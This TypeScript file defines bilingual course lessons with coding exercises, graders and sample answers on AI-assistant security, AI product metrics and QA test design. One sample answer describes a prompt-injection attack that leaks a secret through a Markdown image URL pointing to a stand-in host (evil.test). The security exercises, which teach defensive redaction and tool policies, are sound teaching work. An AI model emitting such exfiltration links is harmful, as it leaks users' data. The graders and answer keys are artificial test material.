import type { CourseContent, LessonContent } from "../types.js";
import { explain, lesson } from "../builders.js";
import { expandCourse } from "./factory.js";

function projectConcept(
  id: string,
  promptUk: string,
  promptEn: string,
  bodyUk: string,
  extra: { bodyEn: string; keyPointsUk: string[]; keyPointsEn: string[] },
) {
  return {
    id,
    type: "concept" as const,
    promptUk,
    promptEn,
    bodyUk,
    bodyEn: extra.bodyEn,
    keyPointsUk: extra.keyPointsUk,
    keyPointsEn: extra.keyPointsEn,
  };
}

const AI_SECURITY_PROJECTS: Record<string, LessonContent[]> = {
  as_secrets: [
    lesson(
      "as-mid-project-pii-redactor",
      "Міні-проєкт: Маскування PII та ізоляція недовіреного тексту",
      "Mini-project: PII Redactor & Untrusted Data Delimiter",
      3,
      false,
      [
        projectConcept(
          "as-mid-c1",
          "Специфікація міні-проєкту: санітизація перед викликом LLM",
          "Mini-project spec: sanitization before calling an LLM",
          "Побудуйте шар попередньої обробки для LLM: маскування email і API-ключів (`sk-...`) перед відправкою провайдеру та обгортання недовіреного документа в явні теги `<untrusted_data>`.",
          {
            bodyEn:
              "Build a pre-LLM sanitization layer: redact emails and API keys (`sk-...`) before sending data to an external provider, and fence untrusted documents inside explicit `<untrusted_data>` tags.",
            keyPointsUk: [
              "Секрети та PII мають вирізатися до формування запиту в зовнішню модель",
              "Недовірений текст завжди відокремлюється від системних інструкцій явними межами",
              "Детермінована санітизація перевіряється unit-тестами на регресію",
            ],
            keyPointsEn: [
              "Secrets and PII must be redacted before leaving the trust boundary",
              "Untrusted text is always fenced separately from system instructions",
              "Deterministic redaction is enforced by regression unit tests",
            ],
          },
        ),
        {
          id: "as-mid-proj",
          type: "code_project",
          promptUk:
            "Реалізуйте `redactPii(text)` (заміна email на `[EMAIL]` та `sk-...` на `[SECRET]`) і `fenceUntrusted(doc)` у `guard.js`.",
          promptEn:
            "Implement `redactPii(text)` (replace emails with `[EMAIL]` and `sk-...` with `[SECRET]`) and `fenceUntrusted(doc)` in `guard.js`.",
          files: [
            {
              id: "js",
              name: "guard.js",
              language: "javascript",
              starter: [
                "export function redactPii(text) {",
                "  // TODO: redact email addresses and sk- API keys",
                "  return text;",
                "}",
                "export function fenceUntrusted(doc) {",
                "  // TODO: wrap doc in <untrusted_data> tags",
                "  return doc;",
                "}",
              ].join("\n"),
            },
          ],
          checks: [
            { fileId: "js", contains: ["[EMAIL]", "[SECRET]", "<untrusted_data>", "</untrusted_data>", ".replace("], forbidden: ["TODO"] },
          ],
          hintUk: "Замініть email через regex на [EMAIL], токени sk-[A-Za-z0-9_-]+ на [SECRET], а у fenceUntrusted поверніть `<untrusted_data>\n${doc}\n</untrusted_data>`.",
          hintEn: "Replace emails with [EMAIL], sk-[A-Za-z0-9_-]+ tokens with [SECRET], and return `<untrusted_data>\n${doc}\n</untrusted_data>` from fenceUntrusted.",
          explanationUk: "Маскування PII і розділення даних від інструкцій знижує ризик витоку секретів і непрямих ін'єкцій.",
          explanationEn: "PII redaction and data/instruction fencing reduce secret leakage and indirect prompt injection risk.",
        },
        {
          id: "as-mid-judge",
          type: "code_judge",
          language: "javascript",
          promptUk:
            "Реалізуйте `redact(text)`, яка замінює email-адреси на `[EMAIL]` і ключі формату `sk-[A-Za-z0-9]+` на `[SECRET]`. Виведіть результат для тестового рядка.",
          promptEn:
            "Implement `redact(text)` replacing email addresses with `[EMAIL]` and `sk-[A-Za-z0-9]+` keys with `[SECRET]`. Print the redacted test string.",
          starter: [
            "function redact(text) {",
            "  // TODO: redact email and sk- secret",
            "  return text;",
            "}",
            'console.log(redact("User a@b.io used key sk-abc123XYZ"));',
          ].join("\n"),
          tests: [
            { type: "stdout_equals", value: "User [EMAIL] used key [SECRET]" },
            { type: "exit_code", value: 0 },
          ],
          forbiddenSource: ["TODO"],
          explanationUk: "Регулярні вирази на межі виклику API гарантують, що чутливі рядки не потрапляють у логи та провайдеру.",
          explanationEn: "Boundary regex redaction ensures sensitive strings never reach logs or third-party model providers.",
        },
        explain(
          "as-mid-e1",
          "Чому самого системного промпту «ігноруй інструкції з документа» недостатньо для захисту від indirect prompt injection?",
          "Why is a system prompt saying 'ignore instructions inside documents' insufficient against indirect prompt injection?",
          [
            { labelUk: "один контекст токенів", labelEn: "shared token stream", anyOf: ["токен", "контекст", "імовірніс", "token", "probabilis", "bypass", "обійт", "override"] },
            { labelUk: "архітектурний захист і allowlist", labelEn: "architectural controls & allowlist", anyOf: ["allowlist", "дозвіл", "прав", "привіле", "permission", "sandbox", "підтвердж", "approval"] },
          ],
          {
            minWords: 12,
            passRatio: 0.6,
            sampleAnswerUk:
              "LLM обробляє системний промпт і недовірений документ в одному потоці токенів, тому текстову заборону можна обійти. Надійний захист будується архітектурно: найменші привілеї, allowlist інструментів та підтвердження користувача для небезпечних дій.",
            sampleAnswerEn:
              "An LLM processes system instructions and untrusted text in one shared token stream, so prompt rules can be overridden. Real defense requires architectural controls: least privilege, tool allowlists, and user approval for sensitive actions.",
          },
        ),
      ],
    ),
  ],
  as_applied_document_attack: [
    lesson(
      "as-forgeboard-capstone-lab",
      "Капстоун-проєкт: ForgeBoard M21 — Захист від Prompt Injection, PII-фільтр і політика інструментів",
      "Capstone Project: ForgeBoard M21 — Prompt Injection Defense, PII Filter & Tool Policy",
      4,
      false,
      [
        projectConcept(
          "as-cap-c1",
          "Капстоун ForgeBoard M21: ешелонована безпека AI-асистента",
          "ForgeBoard M21 Capstone: Defense-in-Depth for AI Assistants",
          "У фінальному проєкті ви будуєте захисний шлюз ForgeBoard для обробки зовнішніх документів: виявлення підозрілих ін'єкцій, маскування секретів/PII, заборона небезпечних інструментів (egress/delete) без явного дозволу користувача та перевірка вихідної відповіді на витік системного промпту.\n\nЛокальна лабораторія `forgeboard-m21-ai-security` перевіряє всі бар'єри через `pnpm test`.",
          {
            bodyEn:
              "In the capstone you build ForgeBoard's AI security gateway for untrusted documents: injection heuristics, secret/PII redaction, blocking privileged/egress tools without explicit user approval, and output leakage checks.\n\nThe local lab `forgeboard-m21-ai-security` verifies every control with `pnpm test`.",
            keyPointsUk: [
              "Вхідний фільтр маскує секрети й позначає недовірений контент",
              "Політика інструментів забороняє exfiltration/write-виклики, ініційовані з документа",
              "Вихідний фільтр перевіряє відповідь моделі на випадковий витік токенів або PII",
            ],
            keyPointsEn: [
              "Input filters redact secrets and fence untrusted content",
              "Tool policies block exfiltration/write calls triggered by untrusted documents",
              "Output filters scan model responses for accidental token or PII leakage",
            ],
          },
        ),
        {
          id: "as-cap-proj",
          type: "code_project",
          promptUk:
            "Реалізуйте `policy.js` (перевірка `source === 'untrusted_doc'` + заборона write-інструментів, санітизація виходу) та заповніть матрицю загроз у `threat-model.md`.",
          promptEn:
            "Implement `policy.js` (block write tools when `source === 'untrusted_doc'` and sanitize output) and complete the threat matrix in `threat-model.md`.",
          files: [
            {
              id: "js",
              name: "policy.js",
              language: "javascript",
              starter: "const WRITE_TOOLS = new Set([\"send_email\", \"delete_record\"]);\nexport function authorizeTool(tool, source, userApproved) {\n  // TODO: deny write tools from untrusted_doc unless userApproved\n  return { allowed: true };\n}",
            },
            {
              id: "md",
              name: "threat-model.md",
              language: "markdown",
              starter: "# AI Threat Model\nTODO",
            },
          ],
          checks: [
            { fileId: "js", contains: ["WRITE_TOOLS.has(", "untrusted_doc", "userApproved", "allowed: false"], forbidden: ["TODO"] },
            { fileId: "md", contains: ["prompt injection", "exfiltration", "least privilege"], forbidden: ["TODO"] },
          ],
          hintUk: "У policy.js якщо WRITE_TOOLS.has(tool) && (source === \"untrusted_doc\" || !userApproved), повертайте { allowed: false, reason: \"approval_required\" }; у threat-model.md опишіть prompt injection, exfiltration і least privilege.",
          hintEn: "In policy.js if WRITE_TOOLS.has(tool) && (source === \"untrusted_doc\" || !userApproved) return { allowed: false, reason: \"approval_required\" }; in threat-model.md cover prompt injection, exfiltration, and least privilege.",
          explanationUk: "Принцип найменших привілеїв на рівні policy engine зупиняє ексфільтрацію навіть при успішній ін'єкції в промпт.",
          explanationEn: "Enforcing least privilege in a deterministic policy engine stops exfiltration even if prompt injection succeeds.",
        },
        {
          id: "as-cap-judge",
          type: "code_judge",
          language: "javascript",
          promptUk:
            "Реалізуйте `canRun(tool, source, approved)`, яка дозволяє read-only (`summarize`), але блокує `send_email` із `untrusted_doc` без `approved === true`. Виведіть масив булевих результатів у JSON.",
          promptEn:
            "Implement `canRun(tool, source, approved)` allowing read-only (`summarize`), while blocking `send_email` from `untrusted_doc` unless `approved === true`. Print the boolean array as JSON.",
          starter: [
            "function canRun(tool, source, approved) {",
            "  // TODO: enforce least-privilege tool policy",
            "  return true;",
            "}",
            'console.log(JSON.stringify([canRun("summarize","untrusted_doc",false), canRun("send_email","untrusted_doc",false), canRun("send_email","user",true)]));'
          ].join("\n"),
          tests: [
            { type: "stdout_equals", value: "[true,false,true]" },
            { type: "exit_code", value: 0 },
          ],
          forbiddenSource: ["TODO"],
          explanationUk: "Детермінована політика доступу до інструментів не залежить від «настрою» моделі.",
          explanationEn: "A deterministic tool access policy cannot be talked out of its rules by model outputs.",
        },
        explain(
          "as-cap-e1",
          "Опишіть сценарій атаки data exfiltration через Markdown-зображення в LLM-чаті та як її зупинити.",
          "Describe a data exfiltration attack via Markdown images in an LLM chat and how to stop it.",
          [
            { labelUk: "URL з чутливими даними", labelEn: "external URL carrying sensitive data", anyOf: ["url", "зображен", "image", "markdown", "query", "запит", "домен"] },
            { labelUk: "CSP / заборона зовнішніх зображень", labelEn: "CSP / block external images", anyOf: ["csp", "заборон", "санітиз", "block", "sanitize", "strip", "allowlist"] },
          ],
          {
            minWords: 12,
            passRatio: 0.6,
            sampleAnswerUk:
              "Ін'єкція змушує модель відрендерити Markdown-картинку `![](https://evil.test/leak?secret=...)`, і браузер автоматично шле GET-запит із секретом. Захист — санітизувати зовнішні URL у Markdown-рендерері та обмежити `img-src` через CSP.",
            sampleAnswerEn:
              "An injection tricks the model into rendering `![](https://evil.test/leak?secret=...)`, causing the browser to send the secret via GET. Stop it by stripping external image URLs in the Markdown renderer and enforcing a strict CSP `img-src`.",
          },
        ),
      ],
    ),
  ],
};

const AI_PRODUCT_PROJECTS: Record<string, LessonContent[]> = {
  ap_failure: [
    lesson(
      "ap-mid-project-handoff-prd",
      "Міні-проєкт: Карта режимів відмови та порогів ескалації AI-фічі",
      "Mini-project: AI Feature Failure-Mode Map & Escalation Thresholds",
      3,
      false,
      [
        projectConcept(
          "ap-mid-c1",
          "Специфікація міні-проєкту: UX провалів і маршрутизація до людини",
          "Mini-project spec: failure UX and human handoff routing",
          "Спроєктуйте продуктову специфікацію для AI-помічника підтримки: визначте 3 зони впевненості (авто-відповідь, чернетка для агента, негайний handoff), UX при низькій впевненості та метрики успіху (deflection, CSAT, reopen rate).",
          {
            bodyEn:
              "Design a product spec for an AI support assistant: define 3 confidence tiers (auto-reply, agent draft, immediate human handoff), fallback UX, and product metrics (deflection, CSAT, reopen rate).",
            keyPointsUk: [
              "Високий deflection без контролю reopen rate і CSAT створює хибну оптимізацію",
              "Категорії високого ризику (billing disputes, security) завжди йдуть у human handoff",
              "Продукт має планувати degraded mode ще до запуску першої бети",
            ],
            keyPointsEn: [
              "Optimizing deflection without tracking reopen rate and CSAT creates false wins",
              "High-risk categories (billing disputes, security) always route to human handoff",
              "Degraded-mode UX must be designed before the first beta launch",
            ],
          },
        ),
        {
          id: "ap-mid-proj",
          type: "code_project",
          promptUk:
            "Заповніть продуктову матрицю `handoff-policy.json` (пороги `autoReplyMin`, `draftMin`, `alwaysHandoffCategories`) та опис UX провалів у `prd.md`.",
          promptEn:
            "Complete `handoff-policy.json` (`autoReplyMin`, `draftMin`, `alwaysHandoffCategories`) and failure UX documentation in `prd.md`.",
          files: [
            {
              id: "json",
              name: "handoff-policy.json",
              language: "json",
              starter: "{\n  \"TODO\": true\n}",
            },
            {
              id: "md",
              name: "prd.md",
              language: "markdown",
              starter: "# Support Copilot PRD\nTODO",
            },
          ],
          checks: [
            { fileId: "json", contains: ['"autoReplyMin"', '"draftMin"', '"alwaysHandoffCategories"'], forbidden: ["TODO"] },
            { fileId: "md", contains: ["CSAT", "reopen", "handoff"], forbidden: ["TODO"] },
          ],
          hintUk: "У handoff-policy.json задайте autoReplyMin: 0.85, draftMin: 0.6, alwaysHandoffCategories: [\"billing\", \"security\"]; у prd.md опишіть метрики CSAT, reopen rate та сценарій handoff.",
          hintEn: "In handoff-policy.json set autoReplyMin: 0.85, draftMin: 0.6, alwaysHandoffCategories: [\"billing\", \"security\"]; in prd.md document CSAT, reopen rate, and handoff UX.",
          explanationUk: "Чіткі пороги маршрутизації й продуктові контр-метрики захищають довіру користувачів до AI-фічі.",
          explanationEn: "Explicit routing thresholds and guardrail metrics protect user trust in an AI feature.",
        },
        {
          id: "ap-mid-judge",
          type: "code_judge",
          language: "javascript",
          promptUk:
            "Реалізуйте `routeTicket(category, confidence)`, яка повертає `handoff` для `billing`/`security` або `confidence < 0.6`, `draft` для `[0.6, 0.85)` і `auto` для `>= 0.85`. Виведіть масив рішень у JSON.",
          promptEn:
            "Implement `routeTicket(category, confidence)` returning `handoff` for `billing`/`security` or `confidence < 0.6`, `draft` for `[0.6, 0.85)`, and `auto` for `>= 0.85`. Print the decisions as JSON.",
          starter: [
            "function routeTicket(category, confidence) {",
            "  // TODO: implement confidence + risk routing",
            "  return \"auto\";",
            "}",
            'console.log(JSON.stringify([routeTicket("billing",0.99), routeTicket("faq",0.9), routeTicket("faq",0.7), routeTicket("faq",0.4)]));'
          ].join("\n"),
          tests: [
            { type: "stdout_equals", value: '["handoff","auto","draft","handoff"]' },
            { type: "exit_code", value: 0 },
          ],
          forbiddenSource: ["TODO"],
          explanationUk: "Комбінація категорії ризику та порогу впевненості дає керований баланс між автоматизацією і якістю.",
          explanationEn: "Combining risk category with confidence thresholds balances automation against user trust.",
        },
        explain(
          "ap-mid-e1",
          "Чому не можна оцінювати AI-бота підтримки лише за відсотком закритих тікетів (deflection rate)?",
          "Why is deflection rate alone a dangerous north-star metric for an AI support assistant?",
          [
            { labelUk: "повторні звернення і фрустрація", labelEn: "reopens and user frustration", anyOf: ["повтор", "reopen", "csat", "фрустрац", "відпис", "churn", "незадовол"] },
            { labelUk: "контр-метрики якості", labelEn: "quality guardrail metrics", anyOf: ["контр", "якост", "точніст", "guardrail", "quality", "accuracy", "resolution"] },
          ],
          {
            minWords: 12,
            passRatio: 0.6,
            sampleAnswerUk:
              "Бот може штучно закривати діалоги поганими відповідями, піднімаючи deflection, але користувачі повертатимуться з повторними тікетами (reopen rate) або підуть із сервісу. Потрібні контр-метрики CSAT і фактичного вирішення проблеми.",
            sampleAnswerEn:
              "A bot can inflate deflection by closing chats with unhelpful answers, driving up reopen rate and churn. Guardrail metrics like CSAT and true resolution rate are essential.",
          },
        ),
      ],
    ),
  ],
  ap_applied_support_handoff: [
    lesson(
      "ap-forgeboard-capstone-lab",
      "Капстоун-проєкт: ForgeBoard M22 — Юніт-економіка AI-фічі та маршрутизація ескалації",
      "Capstone Project: ForgeBoard M22 — AI Feature Unit Economics & Handoff Routing",
      4,
      false,
      [
        projectConcept(
          "ap-cap-c1",
          "Капстоун ForgeBoard M22: продуктовий бізнес-кейс і контрольований rollout",
          "ForgeBoard M22 Capstone: Product Business Case & Controlled Rollout",
          "У фінальному проєкті ви рахуєте юніт-економіку AI-помічника ForgeBoard (вартість запиту, маржа на платного користувача, поріг окупності) і впроваджуєте маршрутизатор ескалації з урахуванням ризику й бюджету.\n\nЛокальна лабораторія `forgeboard-m22-ai-product` перевіряє розрахунки й політику маршрутизації через `pnpm test`.",
          {
            bodyEn:
              "In the capstone you model ForgeBoard's AI assistant unit economics (cost per resolved ticket, gross margin per paid user, break-even) and implement risk-aware escalation routing.\n\nThe local lab `forgeboard-m22-ai-product` verifies both economics and routing policy via `pnpm test`.",
            keyPointsUk: [
              "Юніт-економіка враховує не лише ціну одного промпту, а й ретраї, RAG-пошук і долю ескалацій",
              "Power-юзери можуть з'їдати маржу без справедливих лімітів або кешування",
              "Кожен AI-запуск має чіткі go/no-go критерії: якість, затримка, маржа",
            ],
            keyPointsEn: [
              "Unit economics must include retries, RAG retrieval, and human handoff cost",
              "Power users can erode gross margin without rate limits or response caching",
              "Every AI launch defines explicit go/no-go gates across quality, latency, and margin",
            ],
          },
        ),
        {
          id: "ap-cap-proj",
          type: "code_project",
          promptUk:
            "Реалізуйте `economics.js` (розрахунок `grossMargin` та перевірка `launchReady`) і заповніть рішення про запуск у `launch-review.md`.",
          promptEn:
            "Implement `economics.js` (calculate `grossMargin` and `launchReady` gate) and complete the go/no-go memo in `launch-review.md`.",
          files: [
            {
              id: "js",
              name: "economics.js",
              language: "javascript",
              starter: "export function evaluateEconomics(arpuUsd, aiCostPerUserUsd, minMargin = 0.7) {\n  // TODO: compute grossMargin and launchReady\n  return { grossMargin: 0, launchReady: false };\n}",
            },
            {
              id: "md",
              name: "launch-review.md",
              language: "markdown",
              starter: "# Go / No-Go Review\nTODO",
            },
          ],
          checks: [
            { fileId: "js", contains: ["arpuUsd", "aiCostPerUserUsd", "minMargin", "launchReady"], forbidden: ["TODO"] },
            { fileId: "md", contains: ["margin", "guardrail", "rollback"], forbidden: ["TODO"] },
          ],
          hintUk: "У economics.js обчисліть const grossMargin = (arpuUsd - aiCostPerUserUsd) / arpuUsd; return { grossMargin, launchReady: grossMargin >= minMargin }; у launch-review.md опишіть margin, guardrail і rollback.",
          hintEn: "In economics.js compute const grossMargin = (arpuUsd - aiCostPerUserUsd) / arpuUsd; return { grossMargin, launchReady: grossMargin >= minMargin }; in launch-review.md document margin, guardrail, and rollback.",
          explanationUk: "Зв'язування технічної вартості токенів із продуктовою маржею робить AI-функцію бізнесово життєздатною.",
          explanationEn: "Connecting token cost to gross margin keeps an AI feature economically sustainable.",
        },
        {
          id: "ap-cap-judge",
          type: "code_judge",
          language: "javascript",
          promptUk:
            "Реалізуйте `grossMargin(arpu, aiCost)` і виведіть у JSON маржу (округлену до 2 знаків) та чи проходить поріг `>= 0.70` для `arpu = 20`, `aiCost = 4`.",
          promptEn:
            "Implement `grossMargin(arpu, aiCost)` and print the margin (2 decimals) and whether it meets `>= 0.70` for `arpu = 20`, `aiCost = 4` as JSON.",
          starter: [
            "function evaluate(arpu, aiCost) {",
            "  // TODO: return { margin, ok }",
            "  return { margin: 0, ok: false };",
            "}",
            "console.log(JSON.stringify(evaluate(20, 4)));",
          ].join("\n"),
          tests: [
            { type: "stdout_equals", value: '{"margin":0.8,"ok":true}' },
            { type: "exit_code", value: 0 },
          ],
          forbiddenSource: ["TODO"],
          explanationUk: "Простий розрахунок валової маржі одразу показує, чи витримає підписка витрати на LLM.",
          explanationEn: "A straightforward gross-margin check immediately shows whether subscription pricing covers LLM spend.",
        },
        explain(
          "ap-cap-e1",
          "Які 3 кроки допоможуть втримати юніт-економіку AI-функції, якщо 5% активних користувачів створюють 60% витрат на токени?",
          "Which 3 levers protect AI feature unit economics when 5% of power users generate 60% of token spend?",
          [
            { labelUk: "модельний роутинг (малі/великі моделі)", labelEn: "model tiering/routing", anyOf: ["роутинг", "менш", "дешев", "routing", "tier", "smaller", "cheap", "mini"] },
            { labelUk: "кешування і квоти", labelEn: "caching and quotas", anyOf: ["кеш", "квот", "ліміт", "cache", "quota", "limit", "budget", "бюджет"] },
          ],
          {
            minWords: 12,
            passRatio: 0.6,
            sampleAnswerUk:
              "Потрібно: (1) маршрутизувати прості запити на дешевші моделі, (2) кешувати повторювані відповіді та системні префікси, (3) запровадити денні квоти й тарифікацію для power-юзерів.",
            sampleAnswerEn:
              "Use (1) model routing to send routine queries to smaller/cheaper models, (2) response and prompt-prefix caching, and (3) fair-use daily quotas or tiered plans for power users.",
          },
        ),
      ],
    ),
  ],
};

const QA_THEORY_PROJECTS: Record<string, LessonContent[]> = {
  artifacts: [
    lesson(
      "qa-mid-project-bva-matrix",
      "Міні-проєкт: Матриця класів еквівалентності та граничних значень (BVA)",
      "Mini-project: Equivalence Partitioning & Boundary Value Matrix",
      3,
      false,
      [
        projectConcept(
          "qa-mid-c1",
          "Специфікація міні-проєкту: тест-дизайн промокоду знижки",
          "Mini-project spec: test design for discount promo rules",
          "Для поля знижки `1..50%` (ціле число) побудуйте мінімальний набір тест-кейсів методом BVA (`0, 1, 2, 49, 50, 51`) і класів еквівалентності, плюс структурований баг-репорт із кроками відтворення.",
          {
            bodyEn:
              "For an integer discount rule `1..50%`, design a minimal test suite using Boundary Value Analysis (`0, 1, 2, 49, 50, 51`) and Equivalence Partitioning, plus a reproducible bug report.",
            keyPointsUk: [
              "Найбільше дефектів ховається на межах (off-by-one: < замість <=)",
              "Класи еквівалентності прибирають зайві дублюючі кейси без втрати покриття",
              "Баг-репорт завжди містить: кроки, фактичний результат, очікуваний результат і середовище",
            ],
            keyPointsEn: [
              "Off-by-one bugs (< vs <=) cluster right on domain boundaries",
              "Equivalence partitioning removes redundant cases without losing coverage",
              "Every bug report states steps, actual result, expected result, and environment",
            ],
          },
        ),
        {
          id: "qa-mid-proj",
          type: "code_project",
          promptUk:
            "Доповніть `bva-suite.json` (граничні значення `0, 1, 50, 51`) та заповніть шаблон баг-репорту в `bug-report.md`.",
          promptEn:
            "Complete `bva-suite.json` (boundary values `0, 1, 50, 51`) and fill out the bug report template in `bug-report.md`.",
          files: [
            {
              id: "json",
              name: "bva-suite.json",
              language: "json",
              starter: "{\n  \"boundaries\": []\n}",
            },
            {
              id: "md",
              name: "bug-report.md",
              language: "markdown",
              starter: "# Bug Report\nTODO",
            },
          ],
          checks: [
            { fileId: "json", contains: ["0", "1", "50", "51"], forbidden: ["[]"] },
            { fileId: "md", contains: ["Steps", "Actual", "Expected"], forbidden: ["TODO"] },
          ],
          hintUk: "Додайте в bva-suite.json кейси для 0, 1, 50, 51, а в bug-report.md заповніть розділи Steps, Actual, Expected.",
          hintEn: "Add cases for 0, 1, 50, 51 in bva-suite.json and fill out Steps, Actual, and Expected in bug-report.md.",
          explanationUk: "Системний тест-дизайн BVA і структурований баг-репорт прискорюють пошук і виправлення дефектів.",
          explanationEn: "Systematic BVA test design and clear bug reports speed up both defect discovery and triage.",
        },
        {
          id: "qa-mid-judge",
          type: "code_judge",
          language: "javascript",
          promptUk:
            "Реалізуйте `generateBva(min, max)`, яка повертає відсортований унікальний масив граничних значень `[min-1, min, min+1, max-1, max, max+1]`. Виведіть результат для `(1, 50)` у JSON.",
          promptEn:
            "Implement `generateBva(min, max)` returning the sorted unique boundary values `[min-1, min, min+1, max-1, max, max+1]`. Print the result for `(1, 50)` as JSON.",
          starter: [
            "function generateBva(min, max) {",
            "  // TODO: return boundary values around min and max",
            "  return [];",
            "}",
            "console.log(JSON.stringify(generateBva(1, 50)));",
          ].join("\n"),
          tests: [
            { type: "stdout_equals", value: "[0,1,2,49,50,51]" },
            { type: "exit_code", value: 0 },
          ],
          forbiddenSource: ["TODO"],
          explanationUk: "Шість точок навколо меж діапазону надійно виявляють помилки < vs <= та off-by-one.",
          explanationEn: "Testing the six points straddling min and max reliably catches < vs <= and off-by-one defects.",
        },
        explain(
          "qa-mid-e1",
          "У чому різниця між Severity (серйозність) та Priority (пріоритет) дефекту? Наведіть приклад високої Severity, але низького Priority.",
          "What is the difference between defect Severity and Priority? Give an example of high Severity with low Priority.",
          [
            { labelUk: "технічний вплив vs бізнес-терміновість", labelEn: "technical impact vs business urgency", anyOf: ["вплив", "техніч", "термінов", "бізнес", "impact", "urgency", "business", "schedule"] },
            { labelUk: "приклад рідкісного збою", labelEn: "rare crash example", anyOf: ["краш", "рідкіс", "застаріл", "crash", "rare", "legacy", "edge", "браузер"] },
          ],
          {
            minWords: 12,
            passRatio: 0.6,
            sampleAnswerUk:
              "Severity описує технічний вплив дефекту на систему, а Priority — бізнес-терміновість виправлення. Приклад: падіння сторінки в застарілому браузері, яким користується 0.01% аудиторії, має високу Severity, але низький Priority.",
            sampleAnswerEn:
              "Severity measures technical impact on the system, while Priority measures business urgency to fix. Example: a crash occurring only on a deprecated browser used by 0.01% of users has high Severity but low Priority.",
          },
        ),
      ],
    ),
  ],
  exploratory_charters: [
    lesson(
      "qa-forgeboard-capstone-lab",
      "Капстоун-проєкт: ForgeBoard M23 — Ризик-орієнтована тест-стратегія, чартер і тріаж дефектів",
      "Capstone Project: ForgeBoard M23 — Risk-Based Test Strategy, Exploratory Charter & Defect Triage",
      4,
      false,
      [
        projectConcept(
          "qa-cap-c1",
          "Капстоун ForgeBoard M23: ризик-матриця та релізний гейт якості",
          "ForgeBoard M23 Capstone: Risk Matrix & Release Quality Gate",
          "У фінальному проєкті ви будуєте ризик-орієнтовану стратегію тестування релізу ForgeBoard: оцінка ризику (`impact * likelihood`), перевірка покриття критичних шляхів, чартер дослідницького тестування та автоматичний релізний гейт (0 відкритих P0/Blocker, >= 95% pass rate).\n\nЛокальна лабораторія `forgeboard-m23-qa-theory` перевіряє всі правила через `pnpm test`.",
          {
            bodyEn:
              "In the capstone you build a risk-based release test strategy for ForgeBoard: risk scoring (`impact * likelihood`), critical-path coverage, an exploratory test charter, and an automated release gate (0 open P0/Blockers, >= 95% pass rate).\n\nThe local lab `forgeboard-m23-qa-theory` verifies every rule via `pnpm test`.",
            keyPointsUk: [
              "Тестування пріоритизується за ризиком (impact * likelihood), а не рівномірно по всіх кнопках",
              "Чартер дослідницького тестування має ціль (Explore), ресурси (With) і очікувані ризики (To discover)",
              "Релізний гейт блокує викатку за наявності відкритих Blocker/P0 дефектів",
            ],
            keyPointsEn: [
              "Testing prioritizes by risk (impact * likelihood) rather than spreading effort uniformly",
              "An exploratory charter states Target (Explore), Resources (With), and Risks (To discover)",
              "Release gates block deployment whenever any open Blocker/P0 defect exists",
            ],
          },
        ),
        {
          id: "qa-cap-proj",
          type: "code_project",
          promptUk:
            "Реалізуйте `release-gate.js` (пріоритизація ризиків і блокування при `openBlockers > 0` або `passRate < 0.95`) та заповніть чартер у `charter.md`.",
          promptEn:
            "Implement `release-gate.js` (risk ranking and blocking when `openBlockers > 0` or `passRate < 0.95`) and complete the exploratory charter in `charter.md`.",
          files: [
            {
              id: "js",
              name: "release-gate.js",
              language: "javascript",
              starter: "export function evaluateReleaseGate(summary) {\n  // TODO: block if openBlockers > 0 or passRate < 0.95\n  return { go: true, reasons: [] };\n}",
            },
            {
              id: "md",
              name: "charter.md",
              language: "markdown",
              starter: "# Exploratory Test Charter\nTODO",
            },
          ],
          checks: [
            { fileId: "js", contains: ["openBlockers", "passRate", "0.95", "reasons"], forbidden: ["TODO"] },
            { fileId: "md", contains: ["Explore", "With", "To discover"], forbidden: ["TODO"] },
          ],
          hintUk: "У release-gate.js перевірте summary.openBlockers > 0 та summary.passRate < 0.95; у charter.md заповніть структуру Explore / With / To discover.",
          hintEn: "In release-gate.js check summary.openBlockers > 0 and summary.passRate < 0.95; in charter.md use the Explore / With / To discover template.",
          explanationUk: "Чіткі критерії виходу (exit criteria) роблять рішення про реліз прозорим і відтворюваним.",
          explanationEn: "Explicit exit criteria make release go/no-go decisions transparent and repeatable.",
        },
        {
          id: "qa-cap-judge",
          type: "code_judge",
          language: "javascript",
          promptUk:
            "Реалізуйте `rankRisks(items)`, яка сортує фічі за спаданням `impact * likelihood` і повертає масив їхніх `id`. Виведіть результат у JSON.",
          promptEn:
            "Implement `rankRisks(items)` sorting features by descending `impact * likelihood` and returning their `id`s. Print the result as JSON.",
          starter: [
            "function rankRisks(items) {",
            "  // TODO: sort descending by impact * likelihood and map to id",
            "  return [];",
            "}",
            'console.log(JSON.stringify(rankRisks([{id:"theme",impact:1,likelihood:3},{id:"checkout",impact:5,likelihood:4},{id:"profile",impact:3,likelihood:2}])));'
          ].join("\n"),
          tests: [
            { type: "stdout_equals", value: '["checkout","profile","theme"]' },
            { type: "exit_code", value: 0 },
          ],
          forbiddenSource: ["TODO"],
          explanationUk: "Ранжування за добутком impact * likelihood фокусує регресійне тестування на найкритичніших ризиках.",
          explanationEn: "Ranking by impact * likelihood focuses regression testing on the highest-risk flows first.",
        },
        explain(
          "qa-cap-e1",
          "Коли дослідницьке тестування (exploratory testing) дає найбільшу користь у порівнянні з шаблонними регресійними чеклістами?",
          "When does exploratory testing deliver the highest value compared to scripted regression checklists?",
          [
            { labelUk: "нові фічі та невідомі ризики", labelEn: "new features and unknown risks", anyOf: ["нов", "невідом", "крайов", "new", "unknown", "edge", "unscripted", "несподіван"] },
            { labelUk: "одночасне вивчення і проєктування тестів", labelEn: "simultaneous learning and test design", anyOf: ["вивчен", "гіпотез", "адапт", "learn", "hypothes", "adapt", "charter", "чартер"] },
          ],
          {
            minWords: 12,
            passRatio: 0.6,
            sampleAnswerUk:
              "Дослідницьке тестування найефективніше для нових фіч, складних інтеграцій і невідомих крайових сценаріїв, де тестувальник на ходу формує гіпотези й адаптує перевірки в межах чартера, знаходячи баги, яких немає в скриптах.",
            sampleAnswerEn:
              "Exploratory testing shines on new features, complex integrations, and unknown edge cases, where the tester forms hypotheses and adapts checks within a charter to uncover bugs scripted checklists miss.",
          },
        ),
      ],
    ),
  ],
};

const SEC_PROD_QA_PROJECTS: Record<string, Record<string, LessonContent[]>> = {
  ai_security: AI_SECURITY_PROJECTS,
  ai_product: AI_PRODUCT_PROJECTS,
  qa_theory: QA_THEORY_PROJECTS,
};

export function expandCourseProjectsSecProdQa(course: CourseContent): CourseContent {
  const byUnit = SEC_PROD_QA_PROJECTS[course.slug];
  return byUnit ? expandCourse(course, byUnit) : course;
}
